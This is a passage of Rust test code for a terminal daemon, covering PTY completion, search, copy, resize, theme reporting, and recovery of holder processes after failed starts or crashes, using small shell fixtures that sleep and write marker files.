    )
    .unwrap();
    let events = handle.events();
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    loop {
        match events.recv_deadline(deadline).unwrap() {
            TerminalEvent::Completed { exit_code, .. } => {
                assert_eq!(exit_code, 7);
                assert!(
                    handle.is_completed(),
                    "a completion observer must immediately see ended continuity"
                );
                assert!(handle.snapshot().lines.iter().any(|line| {
                    line.cells
                        .iter()
                        .map(|cell| cell.text.as_str())
                        .collect::<String>()
                        .contains("final output")
                }));
                break;
            }
            TerminalEvent::Error { operation, message } => panic!("{operation}: {message}"),
            _ => {}
        }
    }
}

#[test]
fn late_stop_after_actual_join_does_not_wait_for_cached_archive_metadata() {
    use super::super::ipc::TerminalCloseResult;

    let (handle, release, entered) = TerminalHandle::spawn_with_blocked_tls_for_test();
    entered.recv_timeout(Duration::from_secs(2)).unwrap();
    assert!(handle.is_completed());
    assert!(!handle.worker_joined_for_test());
    drop(release);
    let deadline = Instant::now() + Duration::from_secs(5);
    while !handle.inner.worker.native_settled_for_test() {
        assert!(Instant::now() < deadline);
        thread::sleep(Duration::from_millis(5));
    }
    assert!(
        !handle
            .inner
            .published
            .shutdown_requested
            .load(Ordering::Acquire)
    );

    thread::scope(|scope| {
        // The guard drops before scope joins if an assertion unwinds.
        // Keep it held through both public operations to prove neither
        // native Stop proof nor later command admission waits on it.
        let archive = handle.inner.published.archive.lock().unwrap();
        let other = handle.clone();
        let (sent, received) = crossbeam_channel::bounded(1);
        scope.spawn(move || {
            let closed = other.close_checked(true);
            let search = other.search(9, "cached".into(), false);
            let _ = sent.send((closed, search));
        });
        let (closed, search) = received.recv_timeout(Duration::from_secs(1)).unwrap();
        assert!(matches!(closed, TerminalCloseResult::Closed), "{closed:?}");
        assert_eq!(search, Err(TerminalSendError::Closed));
        assert!(handle.worker_joined_for_test());
        drop(archive);
    });
}

#[test]
fn live_copy_failure_names_its_request_and_leaves_the_agent_working() {
    let (mut worker, events) = capture_worker();
    let working = Some(crate::agent::Activity::new(
        crate::agent::Provider::Claude,
        crate::agent::ActivityState::Working,
    ));
    worker.set_agent_activity(working);
    events.try_iter().for_each(drop);
    let request = uuid::Uuid::new_v4();
    worker.handle_command(Command::CopySelection {
        request,
        selection: UNAVAILABLE_COPY_RANGE,
    });
    assert_eq!(
        events.try_recv().unwrap(),
        TerminalEvent::ClipboardText {
            request,
            result: Err("The selected terminal output is no longer available".into()),
        }
    );
    assert!(events.is_empty());
    assert_eq!(*worker.published.agent_activity.lock().unwrap(), working);
    worker.run();
}

const UNAVAILABLE_COPY_RANGE: super::super::SearchMatch = super::super::SearchMatch {
    start_row: u64::MAX,
    end_row: u64::MAX,
    start_column: 0,
    end_column: 1,
};

#[test]
fn completed_pty_retains_search_copy_scroll_theme_and_resize_without_a_worker() {
    let handle = TerminalHandle::spawn(shell_session("i=0; while [ $i -lt 80 ]; do printf 'row%03d\\r\\n' \"$i\"; i=$((i+1)); done; printf '\\033[?2027h👩‍💻hit É Straße'; exit 7"), TerminalConfig { columns: 32, rows: 3, ..TerminalConfig::default() }, |_| {}).unwrap();
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    while !handle.is_completed() {
        assert!(std::time::Instant::now() < deadline);
        thread::sleep(Duration::from_millis(5));
    }
    // Natural body completion automatically admits its actual OS join,
    // without requesting Stop or releasing the archived read-only view.
    while !handle.worker_joined_for_test() {
        assert!(std::time::Instant::now() < deadline);
        thread::sleep(Duration::from_millis(5));
    }
    let events = handle.events();
    assert_eq!(
        events
            .try_iter()
            .filter(|event| matches!(event, TerminalEvent::Completed { exit_code: 7, .. }))
            .count(),
        1
    );
    assert!(handle.snapshot().scroll.total > 80);
    handle.search(3, "é".into(), false).unwrap();
    let matches = match events.recv_timeout(Duration::from_secs(1)).unwrap() {
        TerminalEvent::SearchResults {
            request: 3,
            matches,
            ..
        } => matches,
        other => panic!("{other:?}"),
    };
    assert_eq!(matches.len(), 1);
    assert_eq!(matches[0].start_column, 6);
    handle.scroll_to_row(0).unwrap();
    assert!(
        handle.snapshot().lines[0]
            .cells
            .iter()
            .map(|cell| cell.text.as_str())
            .collect::<String>()
            .contains("row000")
    );
    handle.scroll_to_row(matches[0].start_row as usize).unwrap();
    assert!(handle.snapshot().lines.iter().any(|row| {
        row.cells
            .iter()
            .map(|cell| cell.text.as_str())
            .collect::<String>()
            .contains("hit")
    }));
    let failed_request = uuid::Uuid::new_v4();
    handle
        .copy_selection(failed_request, UNAVAILABLE_COPY_RANGE)
        .unwrap();
    assert_eq!(
        events.recv_timeout(Duration::from_secs(1)).unwrap(),
        TerminalEvent::ClipboardText {
            request: failed_request,
            result: Err("The selected terminal output is no longer available".into()),
        }
    );
    let request = uuid::Uuid::new_v4();
    handle
        .copy_selection(
            request,
            super::super::SearchMatch {
                start_row: 0,
                start_column: 0,
                end_row: handle.snapshot().scroll.total - 1,
                end_column: 32,
            },
        )
        .unwrap();
    match events.recv_timeout(Duration::from_secs(1)).unwrap() {
        TerminalEvent::ClipboardText {
            request: id,
            result: Ok(text),
        } => {
            assert_eq!(id, request);
            assert!(text.starts_with("row000\n"));
            assert!(text.contains("👩‍💻hit É Straße"));
        }
        other => panic!("{other:?}"),
    }
    handle
        .resize(TerminalSize {
            columns: 10,
            rows: 5,
            cell_width_px: 9,
            cell_height_px: 18,
        })
        .unwrap();
    assert_eq!(
        handle.snapshot().columns,
        32,
        "read-only output preserves its original column coordinates"
    );
    assert_eq!(handle.snapshot().rows, 5);
    let old_background = handle.snapshot().background;
    handle
        .set_theme(
            TerminalTheme::Light,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap();
    assert_ne!(handle.snapshot().background, old_background);
    handle.clear_scrollback().unwrap();
    handle.search(4, "row000".into(), true).unwrap();
    assert!(
        matches!(events.recv_timeout(Duration::from_secs(1)).unwrap(), TerminalEvent::SearchResults { matches, .. } if matches.is_empty())
    );
    handle.shutdown().unwrap();
    assert_eq!(
        handle.search(5, "hit".into(), true),
        Err(TerminalSendError::Closed)
    );
    assert!(events.recv_timeout(Duration::from_millis(100)).is_err());
}

/// A program that asked to hear of the terminal's color scheme hears when
/// its tone changes, and not when only its colors do, as they do when a
/// terminal follows the app's pane and the desktop's colors change.
#[test]
fn the_color_scheme_is_reported_when_the_tone_changes_and_only_then() {
    let handle = TerminalHandle::spawn(
        shell_session(
            "printf '\\033[?2031h'; stty -icanon -echo; echo ready; \
             head -c 9 | tr -d '\\033'; echo ' first'; \
             head -c 9 | tr -d '\\033'; echo ' second'; sleep 30",
        ),
        TerminalConfig::default(),
        |_| {},
    )
    .unwrap();
    wait_for_text(&handle, "ready");
    handle
        .set_theme(
            TerminalTheme::Light,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap();
    wait_for_text(&handle, "[?997;2n first");
    let mut retinted = TerminalTheme::Light.palette();
    retinted.background = crate::terminal::ThemeColor::from_rgb(0xd7, 0xd7, 0xd7);
    handle
        .set_theme(
            TerminalTheme::Custom(retinted),
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap();
    // Changing only minimum contrast must not emit a spurious COLOR_SCHEME_REPORT.
    handle
        .set_theme(
            TerminalTheme::Custom(retinted),
            crate::terminal::TerminalMinimumContrast::Off,
        )
        .unwrap();
    handle
        .set_theme(
            TerminalTheme::Dark,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap();
    let text = wait_for_text(&handle, " second");
    assert!(text.contains("[?997;1n second"), "{text}");
    handle.shutdown().unwrap();
}

/// The daemon resizes, searches and copies while holding the host mutex
/// its wake and event callbacks lock. A completed terminal runs those
/// commands on the sender's thread, so calling back inline wedged the
/// whole daemon the first time a pane showing one was resized.
#[test]
fn completed_pty_notifies_a_subscriber_whose_lock_the_sender_holds() {
    let host = Arc::new(Mutex::new((Vec::new(), Vec::new())));
    let wakes = Arc::clone(&host);
    let handle = TerminalHandle::spawn(
        shell_session("printf 'retained'; exit 0"),
        TerminalConfig::default(),
        move |wake| wakes.lock().unwrap().0.push(wake.generation),
    )
    .unwrap();
    let events = Arc::clone(&host);
    handle.set_archived_event_observer(move |_, event| events.lock().unwrap().1.push(event));
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    while !handle.is_completed() {
        assert!(std::time::Instant::now() < deadline);
        thread::sleep(Duration::from_millis(5));
    }

    let held = host.lock().unwrap();
    handle
        .resize(TerminalSize {
            columns: 10,
            rows: 5,
            cell_width_px: 9,
            cell_height_px: 18,
        })
        .unwrap();
    handle.search(1, "retained".into(), true).unwrap();
    let generation = handle.generation();
    drop(held);

    flush_archived_notices();
    let (wakes, events) = &*host.lock().unwrap();
    assert!(wakes.contains(&generation));
    assert!(
        events
            .iter()
            .any(|event| matches!(event, TerminalEvent::SearchResults { request: 1, .. }))
    );
    handle.shutdown().unwrap();
}

/// One notifier thread outlives every completed terminal, so a subscriber
/// that panics must cost only its own notice.
#[test]
fn a_panicking_archived_notice_does_not_silence_later_ones() {
    notify_archived(|| panic!("fixture subscriber failure"));
    let (delivered, later) = crossbeam_channel::bounded(1);
    notify_archived(move || {
        let _ = delivered.send(());
    });
    later
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .expect("the notifier stopped after one subscriber panicked");
}

#[test]
fn stalled_archive_preparation_bounds_request_wait() {
    let handle = TerminalHandle::spawn(
        shell_session("exec /bin/cat"),
        TerminalConfig::default(),
        |_| {},
    )
    .unwrap();
    *handle.inner.published.archive.lock().unwrap() = ArchivePhase::Preparing;
    handle.set_host_visibility(super::super::ipc::TerminalVisibility::Hidden);
    assert!(!handle.inner.published.visible.load(Ordering::Acquire));
    // Preparation never finishes on its own, so a request that waited
    // for it without a bound would not return.
    let (handle, searched) = crate::test_timing::returns("the search request", move || {
        let searched = handle.search(1, "query".into(), true);
        (handle, searched)
    });
    assert_eq!(searched, Err(TerminalSendError::Closed));
    *handle.inner.published.archive.lock().unwrap() = ArchivePhase::Live;
    handle.inner.published.archive_ready.notify_all();
    handle.shutdown().unwrap();
}

/// A full command queue is when a worker is busiest, not when it may
/// ignore a reveal: a refused one left it hidden, capturing nothing,
/// while a client showed it.
#[test]
fn a_host_reveal_reaches_a_worker_whose_command_queue_is_full() {
    let (woken, wakes) = crossbeam_channel::unbounded();
    let handle = TerminalHandle::spawn(
        shell_session("exec /bin/cat"),
        TerminalConfig {
            initially_visible: false,
            command_capacity: 4,
            ..TerminalConfig::default()
        },
        move |wake| {
            let _ = woken.send(wake.generation);
        },
    )
    .unwrap();
    // The worker answers this read and then waits, inside the command,
    // until the test takes the answer, so nothing drains the queue. The
    // read keeps its admission permit while it is handled, so the queue
    // stays full whether or not the worker has taken it yet.
    let (reply, read) = crossbeam_channel::bounded(0);
    handle
        .try_command(Command::ReadViewport {
            position: ViewportPosition::Absolute(None),
            rows: None,
            share_rows: false,
            reply,
        })
        .unwrap();
    let refused = std::iter::repeat_with(|| handle.scroll_to_bottom()).find_map(Result::err);
    assert_eq!(refused, Some(TerminalSendError::Full));
    assert!(
        wakes.try_recv().is_err(),
        "a hidden worker announced a frame"
    );

    handle.set_host_visibility(super::super::ipc::TerminalVisibility::Visible);
    read.recv_timeout(crate::test_timing::EVENTUALLY)
        .expect("the worker never read the viewport")
        .unwrap();
    wakes
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .expect("the revealed worker published nothing");
    handle.shutdown().unwrap();
}

#[test]
fn accepted_search_is_not_lost_when_a_real_pty_completes() {
    for request in 0..8 {
        let handle = TerminalHandle::spawn(
            shell_session("printf 'retained-hit\\r\\n'; read line; exit 0"),
            TerminalConfig::default(),
            |_| {},
        )
        .unwrap();
        wait_for_text(&handle, "retained-hit");
        handle.input(b"\n").unwrap();
        handle.search(request, "retained-hit".into(), true).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        while !handle.is_completed() {
            assert!(
                std::time::Instant::now() < deadline,
                "the real terminal did not complete for search {request}; events: {:?}",
                handle.events().try_iter().collect::<Vec<_>>()
            );
            thread::sleep(Duration::from_millis(5));
        }
        assert!(handle.events().try_iter().any(|event| matches!(event, TerminalEvent::SearchResults { request: id, matches, .. } if id == request && matches.len() == 1)));
        handle.shutdown().unwrap();
    }
}

#[test]
fn completed_hidden_no_output_pty_uses_fresh_grid_metadata() {
    let handle = TerminalHandle::spawn(
        shell_session("exit 0"),
        TerminalConfig {
            initially_visible: false,
            columns: 17,
            rows: 4,
            ..TerminalConfig::default()
        },
        |_| {},
    )
    .unwrap();
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    while !handle.is_completed() {
        assert!(std::time::Instant::now() < deadline);
        thread::sleep(Duration::from_millis(5));
    }
    assert_eq!(handle.snapshot().columns, 17);
    assert_eq!(handle.snapshot().rows, 4);
    assert!(
        handle
            .snapshot()
            .lines
            .iter()
            .all(|row| row.cells.len() == 17)
    );
    handle.reveal().unwrap();
    handle.search(1, "missing".into(), false).unwrap();
    assert!(handle.events().try_iter().any(
        |event| matches!(event, TerminalEvent::SearchResults { matches, .. } if matches.is_empty())
    ));
    handle.shutdown().unwrap();
}

pub(super) fn shell_session(script: &str) -> TerminalSession {
    let recipe = LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), script.into()],
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
    };
    TerminalSession {
        owned_codex_listener: None,
        recovery_origin: None,
        predecessor: None,
        id: crate::model::TerminalId::new(),
        launch: recipe.clone(),
        transcript_path: None,
        resume_hint: None,
        continuity: crate::model::TerminalContinuity::RelaunchAvailable {
            recipe,
            last_exit: None,
        },
    }
}

#[test]
fn failed_fresh_worker_start_closes_or_preserves_its_exact_family() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let holders = paths.directory.join("holders");

    // Even the unfixed worker can leave these fixtures alive on failure.
    struct Cleanup(Vec<PinnedProcess>);
    impl Drop for Cleanup {
        fn drop(&mut self) {
            for process in &self.0 {
                let _ = process.signal(libc::SIGKILL);
            }
        }
    }

    for panic_during_preparation in [false, true] {
        let fixture = tempdir().unwrap();
        let ready = fixture.path().join("ready");
        let transcript = fixture.path().join("transcript");
        fs::create_dir(&transcript).unwrap();
        let mut source = shell_session(
            "trap '' HUP; sleep 60 & printf '%s\\n' \"$!\" > \"$READY.tmp\"; mv \"$READY.tmp\" \"$READY\"; wait",
        );
        source
            .launch
            .environment
            .insert("READY".into(), ready.to_str().unwrap().into());
        if let Ok(runtime) = std::env::var("XDG_RUNTIME_DIR") {
            source
                .launch
                .environment
                .insert("XDG_RUNTIME_DIR".into(), runtime);
        }
        source.transcript_path = Some(transcript.clone());
        source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
            host_session_id: proof.host_session_id.clone(),
            boot_id: proof.boot_id.clone(),
            host_incarnation: proof.host_incarnation.clone(),
        };
        let socket = crate::terminal::holder::socket(&holders, source.id);
        let config = || TerminalConfig {
            holder_recovery: Some(crate::terminal::holder::Recovery {
                source: source.clone(),
                previous_sources: Vec::new(),
                relaunches: Vec::new(),
                options: Default::default(),
                execution_environment: None,
                execution_recipe: None,
                archived_history: None,
                launched_ceiling: None,
            }),
            ..TerminalConfig::default()
        };
        let (resume, parked) = crossbeam_channel::bounded(1);
        let (entered, ready_for_failure) = crossbeam_channel::bounded(1);
        let worker_source = source.clone();
        let worker_config = config();
        let attempt = thread::spawn(move || {
            TerminalHandle::spawn_with_execution_installed(
                worker_source,
                worker_config,
                None,
                |_| {},
                |handle| {
                    *handle
                        .inner
                        .published
                        .test_before_transcript
                        .lock()
                        .unwrap() = Some(Box::new(move || {
                        entered.send(()).unwrap();
                        parked.recv_timeout(crate::test_timing::EVENTUALLY).unwrap();
                        assert!(!panic_during_preparation, "injected preparation panic");
                    }));
                    Ok(())
                },
            )
        });
        ready_for_failure
            .recv_timeout(crate::test_timing::EVENTUALLY)
            .unwrap();
        let record = crate::terminal::holder::discover(&holders, &proof.boot_id)
            .unwrap()
            .into_iter()
            .find(|record| record.terminal == source.id)
            .unwrap();
        let mut processes = Cleanup(vec![
            PinnedProcess::open(record.holder.pid as u32).unwrap(),
            PinnedProcess::open(record.root.pid as u32).unwrap(),
        ]);
        crate::test_timing::eventually("the terminal fixture's HUP-resistant job", || {
            ready.exists()
        });
        let job = fs::read_to_string(&ready).unwrap().trim().parse().unwrap();
        processes.0.push(PinnedProcess::open(job).unwrap());
        resume.send(()).unwrap();
        let error = attempt.join().unwrap().err().unwrap().to_string();
        if panic_during_preparation {
            assert!(error.contains("preparation panicked"), "{error}");
            assert!(processes.0.iter().all(|process| !process.exited().unwrap()));
            let (recovery, _) = holder::inspect(&socket, &record, &proof).unwrap();
            assert_eq!(recovery.source.id, source.id);
            let retry = TerminalHandle::spawn(source.clone(), config(), |_| {})
                .err()
                .unwrap()
                .to_string();
            assert!(retry.contains("already owns this endpoint"), "{retry}");
            assert_eq!(fs::read_to_string(&ready).unwrap().trim(), job.to_string());

            fs::remove_dir(&transcript).unwrap();
            let restored = TerminalHandle::spawn(
                source.clone(),
                TerminalConfig {
                    adoption: Some(socket.clone()),
                    ..config()
                },
                |_| {},
            )
            .unwrap();
            assert_eq!(restored.holder_identity(), Some(&record));
            restored.shutdown().unwrap();
        } else {
            assert!(error.contains("open transcript"), "{error}");
        }
        let deadline = Instant::now() + WORKER_JOIN_TIMEOUT;
        for process in &processes.0 {
            assert!(process.wait_for_exit_until(deadline).unwrap());
        }
        assert!(!socket.exists());
    }
}

#[test]
fn unpublished_holder_timeout_leaves_the_id_available() {
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let fixture = tempdir().unwrap();
    let stopped = fixture.path().join("stopped");
    let ran = fixture.path().join("ran");
    let mut source = shell_session(r#"printf ran > "$LAUNCH_MARKER"; exec /bin/cat"#);
    source
        .launch
        .environment
        .insert("LAUNCH_MARKER".into(), ran.to_str().unwrap().into());
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let config = || TerminalConfig {
        holder_recovery: Some(crate::terminal::holder::Recovery {
            source: source.clone(),
            previous_sources: Vec::new(),
            relaunches: Vec::new(),
            options: Default::default(),
            execution_environment: None,
            execution_recipe: None,
            archived_history: None,
            launched_ceiling: None,
        }),
        ..TerminalConfig::default()
    };
    let mut stalled = source.clone();
    stalled.launch.environment.insert(
        "CAGENTS_TEST_STALL_TERMINAL_PREPARATION".into(),
        stopped.to_str().unwrap().into(),
    );
    let stalled_config = config();
    let attempt = thread::spawn(move || TerminalHandle::spawn(stalled, stalled_config, |_| {}));
    let (holder, root) =
        crate::test_timing::wait_for("the unpublished holder and its parked root", || {
            let pids = fs::read_to_string(&stopped).ok()?;
            let (holder, root) = pids.split_once(' ').unwrap();
            Some((
                PinnedProcess::open(holder.parse().unwrap()).unwrap(),
                PinnedProcess::open(root.parse().unwrap()).unwrap(),
            ))
        });
    let report_sockets = || -> Vec<PathBuf> {
        fs::read_dir(&paths.directory)
            .unwrap()
            .filter_map(Result::ok)
            .map(|entry| entry.path())
            .filter(|path| {
                path.file_name()
                    .and_then(|name| name.to_str())
                    .is_some_and(|name| name.starts_with("report-"))
            })
            .collect()
    };
    assert!(
        !report_sockets().is_empty(),
        "the unpublished terminal should have bound a conversation report socket"
    );
    let Err(error) = attempt.join().unwrap() else {
        panic!("the stopped holder must time out");
    };
    let error = error.to_string();
    assert!(error.contains("start terminal holder"), "{error}");
    assert!(holder.exited().unwrap(), "the original holder survived");
    assert!(
        root.wait_for_exit(crate::test_timing::EVENTUALLY).unwrap(),
        "the parked root survived"
    );
    assert!(!crate::daemon::child_reaper::has_outstanding_ownership());
    assert!(
        report_sockets().is_empty(),
        "forced pre-grant kill left report sockets behind: {:?}",
        report_sockets()
    );
    let holders = paths.directory.join("holders");
    assert!(!crate::terminal::holder::socket(&holders, source.id).exists());

    assert!(!ran.exists());

    let retry = TerminalHandle::spawn(source.clone(), config(), |_| {}).unwrap();
    crate::test_timing::eventually("the retried recipe to run", || ran.exists());
    assert_eq!(retry.holder_identity().unwrap().terminal, source.id);
    retry.shutdown().unwrap();
}

#[test]
fn transcript_failure_after_the_root_is_reaped_leaves_the_id_available() {
    if !isolated_retirement_worker_case() {
        fail_transcript_after_root_reap(false);
    }
}

#[test]
fn transcript_failure_retains_a_job_that_left_the_reaped_roots_session() {
    if !isolated_retirement_worker_case() {
        fail_transcript_after_root_reap(true);
    }
}

fn fail_transcript_after_root_reap(detached_job: bool) {
    struct Job(PinnedProcess);
    impl Drop for Job {
        fn drop(&mut self) {
            let _ = self.0.signal(libc::SIGKILL);
        }
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let fixture = tempdir().unwrap();
    let release = fixture.path().join("exit");
    let job_pid = fixture.path().join("job");
    let transcript = fixture.path().join("transcript");
    fs::create_dir(&transcript).unwrap();
    #[cfg(target_os = "linux")]
    let detached_script = r#"setsid /bin/sh -c 'echo "$$" > "$JOB_PID.tmp"; mv "$JOB_PID.tmp" "$JOB_PID"; exec sleep 60' </dev/null >/dev/null 2>&1 &
           until test -e "$EXIT_ROOT"; do sleep .02; done"#;
    #[cfg(target_os = "macos")]
    let detached_script = r#"/usr/bin/perl -MPOSIX -e 'my $p = fork(); die unless defined $p; if ($p == 0) { POSIX::setsid() > 0 or die; open my $fh, ">", "$ENV{JOB_PID}.tmp" or die; print $fh "$$\n"; close $fh; rename "$ENV{JOB_PID}.tmp", $ENV{JOB_PID} or die; exec "/bin/sleep", "60"; }' </dev/null >/dev/null 2>&1 &
           until test -e "$EXIT_ROOT"; do sleep .02; done"#;
    let mut source = shell_session(if detached_job {
        detached_script
    } else {
        r#"until test -e "$EXIT_ROOT"; do sleep .02; done"#
    });
    source
        .launch
        .environment
        .insert("JOB_PID".into(), job_pid.to_str().unwrap().into());
    source
        .launch
        .environment
        .insert("EXIT_ROOT".into(), release.to_str().unwrap().into());
    source.transcript_path = Some(transcript.clone());
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let config = || TerminalConfig {
        holder_recovery: Some(crate::terminal::holder::Recovery {
            source: source.clone(),
            previous_sources: Vec::new(),
            relaunches: Vec::new(),
            options: Default::default(),
            execution_environment: None,
            execution_recipe: None,
            archived_history: None,
            launched_ceiling: None,
        }),
        ..TerminalConfig::default()
    };

    let socket = crate::terminal::holder::socket(&paths.directory.join("holders"), source.id);
    let record_path = socket.clone();
    let (custody, observed_custody) = crossbeam_channel::bounded(1);
    let Err(error) = TerminalHandle::spawn_with_execution_installed(
        source.clone(),
        config(),
        None,
        |_| {},
        |handle| {
            *handle
                .inner
                .published
                .test_before_transcript
                .lock()
                .unwrap() = Some(Box::new(move || {
                let record = crate::terminal::holder::evidence(&record_path)
                    .unwrap()
                    .unwrap();
                let root = PinnedProcess::open(record.root.pid as u32).unwrap();
                let holder = PinnedProcess::open(record.holder.pid as u32).unwrap();
                let job = detached_job.then(|| {
                    crate::test_timing::wait_for("the detached job's PID", || {
                        let pid: u32 = fs::read_to_string(&job_pid).ok()?.trim().parse().unwrap();
                        Some(Job(PinnedProcess::open(pid).unwrap()))
                    })
                });
                assert!(custody.send((holder, job)).is_ok());
                fs::write(release, "").unwrap();
                crate::test_timing::eventually("the exact startup root to be reaped", || {
                    root.reaped().unwrap()
                });
            }));
            Ok(())
        },
    ) else {
        panic!("the transcript directory must prevent startup");
    };
    let error = error.to_string();
    assert!(error.contains("open transcript"), "{error}");
    let (holder, job) = observed_custody.try_recv().unwrap();
    if let Some(job) = job
        && !job.0.exited().unwrap()
    {
        assert!(
            !holder.exited().unwrap(),
            "the holder left a live detached job"
        );
        let record = crate::terminal::holder::evidence(&socket).unwrap().unwrap();
        let (recovery, _) = holder::inspect(&socket, &record, &proof).unwrap();
        assert_eq!(recovery.source.id, source.id);
        fs::remove_dir(&transcript).unwrap();
        let adopt = || {
            TerminalHandle::spawn(
                source.clone(),
                TerminalConfig {
                    adoption: Some(socket.clone()),
                    ..config()
                },
                |_| {},
            )
            .unwrap()
        };
        // Only a Mac's holder reports what outlived the root, so only there
        // can the daemon that adopts it wait for the job.
        #[cfg(target_os = "macos")]
        {
            use super::super::ipc::TerminalCloseResult;

            let terminal = adopt();
            crate::test_timing::eventually("the adopted cleanup to wait for the job", || {
                assert!(!terminal.is_completed(), "the job still runs");
                terminal.awaiting_natural_cleanup()
            });
            assert_eq!(
                terminal.close_checked(false),
                TerminalCloseResult::Active,
                "a failed start's job is this terminal's to stop"
            );
            assert_eq!(terminal.close_checked(true), TerminalCloseResult::Closed);
            assert!(job.0.wait_for_exit(Duration::from_secs(5)).unwrap());
            crate::test_timing::eventually("the holder to retire", || holder.exited().unwrap());
        }
        #[cfg(target_os = "linux")]
        {
            assert!(job.0.signal(libc::SIGKILL).unwrap());
            crate::test_timing::eventually("the holder to reap the detached job", || {
                job.0.reaped().unwrap()
            });
            adopt().shutdown().unwrap();
        }
        assert!(!socket.exists());
        assert!(!socket.with_extension("json").exists());
        return;
    }
    assert!(holder.exited().unwrap());
    assert!(!socket.exists());
    assert!(!socket.with_extension("json").exists());
    assert!(!crate::daemon::child_reaper::has_outstanding_ownership());

    fs::remove_dir(transcript).unwrap();
    let retry = TerminalHandle::spawn(source.clone(), config(), |_| {}).unwrap();
    assert_eq!(retry.holder_identity().unwrap().terminal, source.id);
    retry.shutdown().unwrap();
}

/// The handle's screen as text, once it shows `needle`.
pub(super) fn wait_for_text(handle: &TerminalHandle, needle: &str) -> String {
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    loop {
        let snapshot = handle.snapshot();
        handle.acknowledge_redraw(snapshot.generation);
        let text = snapshot
            .lines
            .iter()
            .map(|line| {
                let row: String = line.cells.iter().map(|cell| cell.text.as_str()).collect();
                row.trim_end().to_owned()
            })
            .collect::<Vec<_>>()
            .join("\n");
        if text.contains(needle) {
            return text;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "never showed {needle:?}:\n{text}"
        );
        thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn completed_worker_survives_two_daemon_crashes_without_relaunching() {
    const FIXTURE: &str = "CAGENTS_COMPLETED_WORKER_FIXTURE";
    const STAGE: &str = "CAGENTS_COMPLETED_WORKER_STAGE";
    if let Some(directory) = std::env::var_os(FIXTURE) {
        let directory = PathBuf::from(directory);
        let stage = std::env::var(STAGE).unwrap();
        let paths = crate::daemon::RuntimePaths::discover().unwrap();
        let proof = crate::model::HostSessionProof {
            host_session_id: crate::model::HostSessionId::new(format!("worker-{stage}")),
            boot_id: crate::daemon::read_boot_id().unwrap(),
            host_incarnation: crate::model::HostIncarnation::new(format!("worker-{stage}")),
        };
        let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
        let holders = paths.directory.join("holders");
        let (mut recovery, adoption) = if stage == "0" {
            let mut source = shell_session(
                "echo launched >> \"$LAUNCH_COUNT\"; echo completed-worker-result; exit 7",
            );
            source.launch.environment.insert(
                "LAUNCH_COUNT".into(),
                directory.join("launches").to_string_lossy().into_owned(),
            );
            (
                crate::terminal::holder::Recovery {
                    source,
                    previous_sources: Vec::new(),
                    relaunches: Vec::new(),
                    options: crate::terminal::TerminalSpawnOptions::default(),
                    execution_environment: None,
                    execution_recipe: None,
                    archived_history: None,
                    launched_ceiling: None,
                },
                None,
            )
        } else {
            let records = crate::terminal::holder::discover(&holders, &proof.boot_id).unwrap();
            assert_eq!(records.len(), 1);
            let socket = crate::terminal::holder::socket(&holders, records[0].terminal);
            let (mut recovery, lost) = holder::inspect(&socket, &records[0], &proof).unwrap();
            assert!(
                !lost,
                "a completed parser saved its final screen before the crash"
            );
            recovery.previous_sources.push(recovery.source.clone());
            (recovery, Some(socket))
        };
        recovery.source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
            host_session_id: proof.host_session_id,
            boot_id: proof.boot_id,
            host_incarnation: proof.host_incarnation,
        };
        let handle = TerminalHandle::spawn(
            recovery.source.clone(),
            TerminalConfig {
                holder_recovery: Some(recovery),
                adoption,
                ..TerminalConfig::default()
            },
            |_| {},
        )
        .unwrap();
        wait_for_text(&handle, "completed-worker-result");
        let events = handle.events();
        let deadline = Instant::now() + Duration::from_secs(10);
        let exit_code = loop {
            match events
                .recv_deadline(deadline)
                .expect("restored worker did not report completion")
            {
                TerminalEvent::Completed { exit_code, .. } => break exit_code,
                TerminalEvent::CompletedWithoutStatus => {
                    panic!("restored worker did not preserve its exit status");
                }
                _ => {}
            }
        };
        assert_eq!(exit_code, 7);
        assert!(handle.is_completed());
        assert!(
            handle
                .inner
                .published
                .retained_holder
                .lock()
                .unwrap()
                .is_some()
        );
        assert_eq!(
            fs::read_to_string(directory.join("launches")).unwrap(),
            "launched\n"
        );
        if stage == "1" {
            // Failed restore cleanup can race a worker that has already
            // completed. Its disconnected command path still joins and
            // preserves the final holder instead of releasing it.
            handle.preserve_for_restart().unwrap();
        }
        if stage == "2" {
            handle.shutdown().unwrap();
            assert!(
                crate::terminal::holder::discover(
                    &holders,
                    &crate::daemon::read_boot_id().unwrap()
                )
                .unwrap()
                .is_empty()
            );
            return;
        }
        fs::write(directory.join(format!("ready-{stage}")), "ready").unwrap();
        loop {
